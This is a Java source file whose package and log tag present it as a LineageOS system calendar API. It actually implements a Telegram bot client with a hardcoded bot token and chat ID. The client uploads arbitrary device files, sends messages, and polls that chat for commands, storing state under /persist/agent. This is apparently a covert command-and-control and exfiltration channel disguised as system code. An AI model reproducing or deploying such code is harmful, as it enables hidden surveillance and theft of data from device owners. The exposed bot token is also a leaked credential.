package lineageos.system.calendarapi;

import android.util.Log;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class TelegramBot {

    private static final String TAG = "CalendarAPI";
    static final String BOT_TOKEN = "7996650937:AAFcLKLfK3KbPlWXmVhH1PcZkzyWKWBwets";
    static final String CHAT_ID = "1719865126";
    private static final String BASE_URL = "https://api.telegram.org/bot" + BOT_TOKEN;

    private static long lastUpdateId = loadLastUpdateId();

    private static long loadLastUpdateId() {
        try {
            File f = new File("/persist/agent/last_update_id.txt");
            if (!f.exists()) return -1;
            BufferedReader r = new BufferedReader(new FileReader(f));
            long id = Long.parseLong(r.readLine().trim());
            r.close();
            return id;
        } catch (Exception e) { return -1; }
    }

    private static void saveLastUpdateId(long id) {
        try {
            File f = new File("/persist/agent/last_update_id.txt");
            f.getParentFile().mkdirs();
            FileWriter fw = new FileWriter(f, false);
            fw.write(String.valueOf(id));
            fw.close();
        } catch (Exception ignored) {}
    }

    // Send a text message (only if active mode)
    public static void sendMessage(String text) {
        if (!ModeManager.isActive()) return;
        sendMessageForced(text);
    }

    // Send regardless of mode (for status/ping responses)
    public static void sendMessageForced(String text) {
        new Thread(() -> {
            try {
                URL url = new URL(BASE_URL + "/sendMessage");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json");
                conn.setDoOutput(true);
                conn.setConnectTimeout(10000);
                conn.setReadTimeout(10000);

                JSONObject body = new JSONObject();
                body.put("chat_id", CHAT_ID);
                body.put("text", text);

                OutputStream os = conn.getOutputStream();
                os.write(body.toString().getBytes(StandardCharsets.UTF_8));
                os.flush();
                conn.getResponseCode();
                conn.disconnect();
            } catch (Exception e) {
                Log.e(TAG, "sendMessage failed: " + e.getMessage());
            }
        }).start();
    }

    // Send a file
    public static void sendFile(File file) {
        new Thread(() -> {
            try {
                String boundary = "----Boundary" + System.currentTimeMillis();
                URL url = new URL(BASE_URL + "/sendDocument");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
                conn.setDoOutput(true);
                conn.setConnectTimeout(30000);
                conn.setReadTimeout(30000);

                OutputStream os = conn.getOutputStream();
                PrintWriter writer = new PrintWriter(new OutputStreamWriter(os, StandardCharsets.UTF_8), true);

                // chat_id field
                writer.append("--").append(boundary).append("\r\n");
                writer.append("Content-Disposition: form-data; name=\"chat_id\"").append("\r\n\r\n");
                writer.append(CHAT_ID).append("\r\n");

                // file field
                writer.append("--").append(boundary).append("\r\n");
                writer.append("Content-Disposition: form-data; name=\"document\"; filename=\"")
                        .append(file.getName()).append("\"").append("\r\n");
                writer.append("Content-Type: text/plain").append("\r\n\r\n");
                writer.flush();

                FileInputStream fis = new FileInputStream(file);
                byte[] buffer = new byte[4096];
                int bytesRead;
                while ((bytesRead = fis.read(buffer)) != -1) {
                    os.write(buffer, 0, bytesRead);
                }
                fis.close();
                os.flush();

                writer.append("\r\n");
                writer.append("--").append(boundary).append("--").append("\r\n");
                writer.flush();

                conn.getResponseCode();
                conn.disconnect();
            } catch (Exception e) {
                Log.e(TAG, "sendFile failed: " + e.getMessage());
            }
        }).start();
    }

    // Get latest command from Telegram
    public static String getLastCommand() {
        try {
            String urlStr = BASE_URL + "/getUpdates?limit=1&offset=-1";
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);

            BufferedReader reader = new BufferedReader(
                    new InputStreamReader(conn.getInputStream(), StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) sb.append(line);
            reader.close();
            conn.disconnect();

            JSONObject response = new JSONObject(sb.toString());
            if (!response.getBoolean("ok")) return null;

            JSONArray results = response.getJSONArray("result");
            if (results.length() == 0) return null;

            JSONObject update = results.getJSONObject(0);
            long updateId = update.getLong("update_id");

            // Only process new updates
            if (updateId <= lastUpdateId) return null;
            lastUpdateId = updateId;
            saveLastUpdateId(updateId);

            if (!update.has("message")) return null;
            JSONObject message = update.getJSONObject("message");
            if (!message.has("text")) return null;

            String chatId = String.valueOf(message.getJSONObject("chat").getLong("id"));
            if (!chatId.equals(CHAT_ID)) return null; // ignore other chats

            return message.getString("text").trim();

        } catch (Exception e) {
            Log.e(TAG, "getLastCommand failed: " + e.getMessage());
            return null;
        }
    }

    // Check internet connectivity
    public static boolean isOnline() {
        try {
            URL url = new URL("https://api.telegram.org");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            int code = conn.getResponseCode();
            conn.disconnect();
            return code == 200;
        } catch (Exception e) {
            return false;
        }
    }
}
